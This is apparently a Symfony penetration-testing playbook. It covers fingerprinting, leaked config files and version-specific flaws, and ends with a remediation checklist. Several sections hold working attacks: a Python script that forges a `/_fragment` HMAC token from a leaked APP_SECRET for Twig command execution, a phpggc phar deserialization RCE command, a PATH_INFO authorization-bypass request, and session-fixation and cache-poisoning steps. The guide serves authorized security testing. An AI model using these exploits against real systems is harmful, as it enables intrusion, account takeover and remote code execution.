# Symfony Pentest Field Playbook

Targets: Symfony apps and any CMS/product embedding Symfony components (Drupal, Shopware, Ibexa, OroCRM).

Version notes that matter: 5.4 LTS EOL Nov 2025; 7.4 LTS (Nov 2025 – Nov 2029); micro releases carry most 2024–2026 fixes — always confirm exact patch level, not just minor.

## Finger-printing

When to use: first contact with any PHP target, and whenever headers or 404 pages look non-generic.

1. Inspect response headers and cookies.
   - `X-Powered-By: Symfony`
   - `X-Debug-Token`, `X-Debug-Token-Link`
   - Cookies: `sf_redirect`, `sf_session`, `MOCKSESSID`
2. Pull composer metadata for exact versions.
3. Probe Symfony-only routes (see table).
4. Wordlist: `symfony.txt` with ffuf/feroxbuster — target `/_fragment`, `/_profiler`, `.env`, `.htaccess`.

```
curl -s https://target/vendor/composer/installed.json | jq '.[] | select(.name|test("symfony/")) | .name,.version'
```

| Path | Meaning |
|---|---|
| `/_profiler` | Symfony Profiler + debug toolbar |
| `/_wdt/` | Web Debug Toolbar |
| `/_error/{code}.{_format}` | Pretty error pages |
| `/app_dev.php`, `/config.php`, `/config_dev.php` | Pre-4.0 dev front-controllers |
| `/_fragment` | ESI/HInclude render entry point (see RCE section) |

## Interesting files & endpoints

When to use: after fingerprinting, before any deep exploitation — most Symfony wins are just leaked config.

1. Fetch each path; treat any hit as a finding until proven otherwise.

| Path | Why it matters |
|---|---|
| `/.env`, `/.env.local`, `/.env.prod` | Leaks `APP_SECRET`, DB creds, SMTP, cloud keys |
| `/.git`, `/.svn`, `/.hg` | Source disclosure → credentials, business logic |
| `/var/log/*.log`, `/log/dev.log` | Stack traces from web-root misconfig |
| `/_profiler` | Request history, config, service container, `APP_SECRET` (≤ 3.4) |
| `/_fragment` | RCE once `APP_SECRET` is known |
| `/vendor/phpunit/phpunit/phpunit` | PHPUnit RCE (CVE-2017-9841) |
| `/index.php/_error/{code}` | Fingerprint, sometimes leaks exception traces |

## Exposed profiler token mining

When to use: `/_profiler` returns 404 but API responses still carry debug headers, or the profiler search page is reachable.

Precondition: debug/profiler enabled in the environment (non-production `APP_ENV`).

1. Request an API route and capture the token header.
2. Fetch the profile by token.
3. Review request, routing, log and security collectors — the app's own collectors leak sensitive data.
4. If `/_profiler` is public, use its search view to enumerate tokens for other requests.
   - One token found does not prove access to other profiles; test each.
5. Confirm a restricted deployment denies both the search page and token URLs (expected: 403/404).

```
curl -i -H 'Accept: application/json' https://target/api/example
curl -i https://target/_profiler/KNOWN_TOKEN
```

## HEAD bypasses method-scoped controller checks

When to use: route is meant to be GET-only protected (reports, exports, admin pages) and the target runs a vulnerable build.

Precondition: affected Symfony 7.4 (< 7.4.12) or 8.0 (< 8.0.12). Applies to `#[IsGranted(..., methods: ['GET'])]`, `#[IsSignatureValid]`, `#[IsCsrfTokenValid]`.

1. Compare unauthenticated GET vs HEAD on the same route.
2. Protected GET + successful HEAD = lead.
3. Confirm via response headers or an authorized, reversible side effect (HEAD has no body).
4. Distinguish from a web server answering HEAD without invoking the controller.
5. White-box: grep controllers for `methods: ['GET']` on those attributes; check reachability via HEAD.

```
curl -i https://target/protected/report
curl -I https://target/protected/report
```

## UX Live Component checksum replay

When to use: target uses `symfony/ux-live-component` and exposes a component with security-relevant props.

Precondition: affected versions < 2.36.0 (2.x) and < 3.1.0 (3.x). Needs a writable source prop you control and a read-only security-relevant target prop.

1. Capture a legitimately signed props blob from a component whose value you can choose.
2. Replay the unchanged value + checksum into a different component or the other slot (`props` vs `propsFromParent`) with matching prop keys.
3. Interpret: state change in a read-only prop = cross-component/cross-slot authorization confusion.
4. Control: modifying the value itself must still fail checksum validation (otherwise you are not testing the binding bug).

## UX Autocomplete wildcard oracle

When to use: public Symfony UX Autocomplete entity endpoint found.

Precondition: affected `symfony/ux-autocomplete` < 2.36.0 / < 3.1.0. Default `security => false` means the endpoint is often public.

1. Send an ordinary search, then the same search with `%` and `_`.
2. `%` returning a broad result set = LIKE wildcard passed unescaped as a bound value (matching/data exposure, not SQLi).
3. `_` probes single-character positions.
4. Check whether `searchable_fields` includes sensitive entity properties and whether the response/result count leaks matches.

## APP_SECRET disclosure → RCE via /_fragment

When to use: `APP_SECRET` obtained from `/.env`, `/_profiler`, or a leaked source tree — and `/_fragment` is reachable.

Precondition: valid 32-char `APP_SECRET`; ESI/HInclude enabled (`framework.esi` / fragment listener). Still exploitable on modern targets when debug is left on or `.env` is exposed.

1. Recover the secret and decode it as hex.
2. Build the query string exactly as sent (order matters for the HMAC).
3. Compute `HMAC-SHA256(secret, querystring)` — hex digest, passed as `_token`.
4. Send the request and check for command output in the rendered fragment.

```
import hmac, hashlib, requests, urllib.parse as u
secret = bytes.fromhex('deadbeef…')
payload = "{{['id']|filter('system')}}" # RCE in Twig
query = {
'template': '@app/404.html.twig',
'filter': 'raw',
'_format': 'html',
'_locale': 'en',
'globals[cmd]': 'id'
}
qs = u.urlencode(query, doseq=True)
token = hmac.new(secret, qs.encode(), hashlib.sha256).hexdigest()
r = requests.get(f"https://target/_fragment?{qs}&_token={token}")
print(r.text)
```

Token helper (Go `sf-encoder`, or any HMAC tool):

```
python -c "import hmac,hashlib;print(hmac.new(bytes.fromhex('SECRET'), b'QUERYSTRING', hashlib.sha256).hexdigest())"
```

## PATH_INFO authorization bypass

When to use: target exposes `index.php` front-controller and access rules key off the leading `/`.

Precondition: `symfony/http-foundation` below 5.4.50 / 6.4.29 / 7.3.7. Path normalization can drop the leading `/`, breaking rules that assume `/admin/...`.

1. Send a request with a crafted `PATH_INFO` header.
2. Compare against the same path requested normally.
3. Protected content without redirect/auth = vulnerable normalization.

```
curl -i -H 'PATH_INFO: admin/secret' https://target/index.php
```

Remediation: upgrade `symfony/http-foundation` or full framework to the fixed patch level.

## Runtime APP_ENV/APP_DEBUG override via argv

When to use: target runs Symfony Runtime with a non-SAPI runtime (CLI/FrankenPHP-style server) and `register_argc_argv=On`.

Precondition: `register_argc_argv=On`, non-SAPI runtime, versions < 5.4.46 / 6.4.14 / 7.1.7.

1. Look for `/?--env=prod`-style parameters being honoured.
2. Check logs for flipped `APP_ENV`/`APP_DEBUG`.
3. Run the Nuclei template, then verify the exposure manually.

```
nuclei -u https://target -t http/cves/2024/CVE-2024-50340.yaml
```

## MSYS2/Git-Bash argument mangling (Windows Process)

When to use: Windows target, PHP launched from MSYS2/Git-Bash/mingw, and you can influence `Process` arguments (uploaded script, Composer/CLI helpers).

Precondition: versions < 5.4.51 / 6.4.33 / 7.3.11 / 7.4.5 / 8.0.5, Windows + MSYS2 runtime.

1. Craft arguments containing `=` (e.g. `E:/=tmp/delete`) so the path is rewritten.
2. Expect destructive calls (`rmdir`, `del`) to target unintended directories.

## Windows Process PATH hijack

When to use: Windows target with a writable web root and a trigger that runs `Process` (archive extraction, PDF generation).

Precondition: versions < 5.4.50 / 6.4.14 / 7.1.7.

1. Upload `tar.exe`, `cmd.exe` or similar into the writable web root (current working directory is searched before `PATH`).
2. Trigger the `Process` call.
3. Result: command execution as the web user.

## UX attribute injection / XSS

When to use: app renders user-defined attributes into Twig components (admin CMS, email builder).

Precondition: `symfony/ux-twig-component` and `symfony/ux-live-component` < 2.25.1 — `{{ attributes }}` rendered unescaped.

1. Place JS in an attribute value passed to a custom component.
2. Trigger rendering of the component.
3. Confirm the payload echoes unescaped in the output.

## Open redirect via URI validation

When to use: target implements its own redirect parameter (login `next`, `redirect_uri`, `returnTo`).

Precondition: `symfony/http-foundation` < 5.4.46 / 6.4.14 / 7.1.7 — special URI characters validated differently than browsers.

1. Inject special characters into the redirect target.
2. Confirm the Location header points at an attacker-controlled domain.

## Session fixation

When to use: login flow reachable; you can set cookies client-side.

Precondition: versions < the 5.4.45 / 6.4.13 / 7.1.5 fix line — auth guard reused an existing session ID after login.

1. Set a session cookie of your choice.
2. Have the victim authenticate with that cookie present.
3. Reuse the same cookie value afterwards to hijack the account.

## Twig sandbox XSS

When to use: app exposes user-controlled templates (admin CMS, email builder).

Precondition: versions < the 5.4.45 / 6.4.13 / 7.1.5 fix line — `nl2br` filter usable to escape the sandbox.

1. Submit a template payload abusing `nl2br` to inject JS.
2. Confirm script execution in the rendered output.

## Symfony 1/2 deserialization gadgets (legacy)

When to use: legacy target still on Symfony 1/2, with `unserialize()` reachable (upload endpoints, cache, `phar://` wrappers).

1. Use `phpggc` to build a `phar://` payload from the `symfony/1` `system` id (gadget: `sfNamespacedParameterHolder`).
2. Trigger deserialization of the uploaded file.
3. Result: RCE.

```
phpggc Symfony/RCE1 system id -p phar://payload.phar
```

## Symfony CLI / cache poisoning

When to use: `bin/console` is reachable via PHP-FPM, a direct CLI upload, or a writable project root.

1. Confirm the console runs.
2. Warm/clear cache with attacker-influenced content.
3. Write a malicious Twig template or a serialized gadget into the cache directory.
4. Trigger rendering on the next request.

```
php bin/console about # confirm it works
php bin/console cache:clear --no-warmup
```

## Tooling

| Tool | Use |
|---|---|
| `ambionics/symfony-exploits` | secret-fragment RCE, debugger route discovery |
| `phpggc` | gadget chains for Symfony 1 & 2 |
| `sf-encoder` | compute `_fragment` HMAC token |

## Defensive checklist (for reporting remediation)

| Issue | Fix |
|---|---|
| Debug tooling exposed | Never deploy `APP_ENV=dev` / `APP_DEBUG=1`; block `/_profiler`, `/_wdt`, `/app_dev.php` at the web server |
| Secrets in document root | Store `APP_SECRET`/DB creds in env vars or `vault/secrets.local.php` |
| Outdated framework | Stay on LTS patch level: 5.4 (until Nov 2025), 6.4 (until Nov 2027), 7.4 (until Nov 2029); subscribe to advisories |
| Windows Process abuse | Patch to fixed versions; add `open_basedir` / `disable_functions` as defence in depth |
